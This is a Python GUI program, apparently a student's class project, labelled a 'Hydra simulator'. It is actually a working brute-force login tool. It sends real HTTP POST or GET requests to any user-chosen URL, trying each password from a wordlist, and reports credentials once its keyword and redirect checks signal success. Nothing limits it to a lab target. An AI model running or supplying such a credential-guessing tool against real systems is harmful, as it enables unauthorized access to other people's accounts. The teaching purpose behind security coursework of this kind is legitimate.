#!/usr/bin/env python3
"""
Hydra-like Brute Force Tool Simulator
Names:  Sahil Bhatti       
Roll Number:         261927010             
Session:              Fall 2025
Section:              A
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import requests
from threading import Thread
import time

class HydraSimulator:
    def __init__(self, root):
        self.root = root
        self.root.title("Hydra Simulator - CSCS321 Class Project")
        self.root.geometry("800x600")
        self.root.resizable(True, True)
        
        # Variables to store user inputs
        self.target_url = tk.StringVar()
        self.username = tk.StringVar()
        self.password_file = tk.StringVar()
        self.login_field = tk.StringVar(value="username")
        self.password_field = tk.StringVar(value="password")
        self.method = tk.StringVar(value="POST")
        self.is_running = False
        
        self.create_widgets()
    
    def create_widgets(self):
        # Main frame
        main_frame = ttk.Frame(self.root, padding="10")
        main_frame.grid(row=0, column=0, sticky=(tk.W, tk.E, tk.N, tk.S))
        
        # Title
        title_label = ttk.Label(main_frame, text="Hydra-like Brute Force Simulator", 
                               font=("Arial", 16, "bold"))
        title_label.grid(row=0, column=0, columnspan=2, pady=(0, 20))
        
        # Target URL
        ttk.Label(main_frame, text="Target URL:").grid(row=1, column=0, sticky=tk.W, pady=5)
        ttk.Entry(main_frame, textvariable=self.target_url, width=50).grid(row=1, column=1, pady=5, sticky=(tk.W, tk.E))
        
        # Username
        ttk.Label(main_frame, text="Username:").grid(row=2, column=0, sticky=tk.W, pady=5)
        ttk.Entry(main_frame, textvariable=self.username, width=50).grid(row=2, column=1, pady=5, sticky=(tk.W, tk.E))
        
        # Password File
        ttk.Label(main_frame, text="Password File:").grid(row=3, column=0, sticky=tk.W, pady=5)
        file_frame = ttk.Frame(main_frame)
        file_frame.grid(row=3, column=1, sticky=(tk.W, tk.E), pady=5)
        ttk.Entry(file_frame, textvariable=self.password_file, width=40).grid(row=0, column=0, sticky=(tk.W, tk.E))
        ttk.Button(file_frame, text="Browse", command=self.browse_file).grid(row=0, column=1, padx=(5, 0))
        
        # Login Field Name
        ttk.Label(main_frame, text="Login Field Name:").grid(row=4, column=0, sticky=tk.W, pady=5)
        ttk.Entry(main_frame, textvariable=self.login_field, width=50).grid(row=4, column=1, pady=5, sticky=(tk.W, tk.E))
        
        # Password Field Name
        ttk.Label(main_frame, text="Password Field Name:").grid(row=5, column=0, sticky=tk.W, pady=5)
        ttk.Entry(main_frame, textvariable=self.password_field, width=50).grid(row=5, column=1, pady=5, sticky=(tk.W, tk.E))
        
        # HTTP Method
        ttk.Label(main_frame, text="HTTP Method:").grid(row=6, column=0, sticky=tk.W, pady=5)
        method_combo = ttk.Combobox(main_frame, textvariable=self.method, values=["POST", "GET"], state="readonly")
        method_combo.grid(row=6, column=1, sticky=tk.W, pady=5)
        
        # Buttons
        button_frame = ttk.Frame(main_frame)
        button_frame.grid(row=7, column=0, columnspan=2, pady=20)
        
        ttk.Button(button_frame, text="Start Attack", command=self.start_attack).grid(row=0, column=0, padx=(0, 10))
        ttk.Button(button_frame, text="Stop Attack", command=self.stop_attack).grid(row=0, column=1, padx=(0, 10))
        ttk.Button(button_frame, text="Clear Log", command=self.clear_log).grid(row=0, column=2, padx=(0, 10))
        ttk.Button(button_frame, text="Exit", command=self.root.quit).grid(row=0, column=3)
        
        # Results/Log Area
        ttk.Label(main_frame, text="Attack Log:").grid(row=8, column=0, sticky=tk.W, pady=(10, 0))
        self.log_area = scrolledtext.ScrolledText(main_frame, width=70, height=20, state=tk.DISABLED)
        self.log_area.grid(row=9, column=0, columnspan=2, sticky=(tk.W, tk.E, tk.N, tk.S), pady=(5, 0))
        
        # Progress bar
        self.progress = ttk.Progressbar(main_frame, mode='indeterminate')
        self.progress.grid(row=10, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=10)
        
        # Configure grid weights
        main_frame.columnconfigure(1, weight=1)
        main_frame.rowconfigure(9, weight=1)
        self.root.columnconfigure(0, weight=1)
        self.root.rowconfigure(0, weight=1)
    
    def browse_file(self):
        from tkinter import filedialog
        filename = filedialog.askopenfilename(title="Select Password File", 
                                            filetypes=[("Text files", "*.txt"), ("All files", "*.*")])
        if filename:
            self.password_file.set(filename)
    
    def log_message(self, message):
        self.log_area.config(state=tk.NORMAL)
        self.log_area.insert(tk.END, f"{message}\n")
        self.log_area.see(tk.END)
        self.log_area.config(state=tk.DISABLED)
    
    def clear_log(self):
        self.log_area.config(state=tk.NORMAL)
        self.log_area.delete(1.0, tk.END)
        self.log_area.config(state=tk.DISABLED)
    
    def validate_inputs(self):
        if not self.target_url.get():
            messagebox.showerror("Error", "Please enter Target URL")
            return False
        if not self.username.get():
            messagebox.showerror("Error", "Please enter Username")
            return False
        if not self.password_file.get():
            messagebox.showerror("Error", "Please select Password File")
            return False
        return True
    
    def start_attack(self):
        if not self.validate_inputs():
            return
        
        self.is_running = True
        self.progress.start(10)
        self.log_message("[+] Starting brute force attack...")
        self.log_message(f"[+] Target: {self.target_url.get()}")
        self.log_message(f"[+] Username: {self.username.get()}")
        self.log_message(f"[+] Password file: {self.password_file.get()}")
        self.log_message("[+] Attack in progress...\n")
        
        # Start attack in a separate thread to keep GUI responsive
        attack_thread = Thread(target=self.run_attack)
        attack_thread.daemon = True
        attack_thread.start()
    
    def stop_attack(self):
        self.is_running = False
        self.progress.stop()
        self.log_message("\n[!] Attack stopped by user")
    
    def run_attack(self):
        try:
            # Read password file
            with open(self.password_file.get(), 'r', encoding='utf-8', errors='ignore') as f:
                passwords = [line.strip() for line in f if line.strip()]
            
            total_passwords = len(passwords)
            self.log_message(f"[+] Loaded {total_passwords} passwords")
            
            for i, password in enumerate(passwords, 1):
                if not self.is_running:
                    break
                
                self.log_message(f"Trying {i}/{total_passwords}: {password}")
                
                # Prepare request data
                data = {
                    self.login_field.get(): self.username.get(),
                    self.password_field.get(): password
                }
                
                try:
                    if self.method.get() == "POST":
                        response = requests.post(self.target_url.get(), data=data, timeout=10)
                    else:
                        response = requests.get(self.target_url.get(), params=data, timeout=10)
                    
                    # Basic success detection (you may need to customize this)
                    if self.detect_success(response, password):
                        self.log_message(f"\n[SUCCESS] Valid credentials found!")
                        self.log_message(f"Username: {self.username.get()}")
                        self.log_message(f"Password: {password}")
                        self.is_running = False
                        break
                    
                    # Small delay to avoid overwhelming the server
                    time.sleep(0.1)
                    
                except requests.RequestException as e:
                    self.log_message(f"[ERROR] Request failed: {str(e)}")
                    continue
            
            if self.is_running:
                self.log_message("\n[!] Attack completed. No valid credentials found.")
            
            self.progress.stop()
            self.is_running = False
            
        except Exception as e:
            self.log_message(f"[CRITICAL ERROR] {str(e)}")
            self.progress.stop()
            self.is_running = False
    
    def detect_success(self, response, password):
        """
        Basic success detection logic
        You may need to customize this based on the target application
        """
        # Check for common success indicators
        success_indicators = [
            "dashboard", "welcome", "logout", "success", "profile",
            "Dashboard", "Welcome", "Logout", "Success", "Profile"
        ]
        
        # Check if any success indicator is in the response text
        for indicator in success_indicators:
            if indicator in response.text:
                return True
        
        # Check for redirect to a different page (common in successful logins)
        if response.status_code in [301, 302]:
            return True
        
        # Check for absence of error messages
        error_indicators = [
            "error", "invalid", "incorrect", "failed", "wrong",
            "Error", "Invalid", "Incorrect", "Failed", "Wrong"
        ]
        
        # If no error indicators found, it might be a success
        error_found = any(indicator in response.text for indicator in error_indicators)
        
        return not error_found and response.status_code == 200

def main():
    root = tk.Tk()
    app = HydraSimulator(root)
    root.mainloop()

if __name__ == "__main__":
    main()
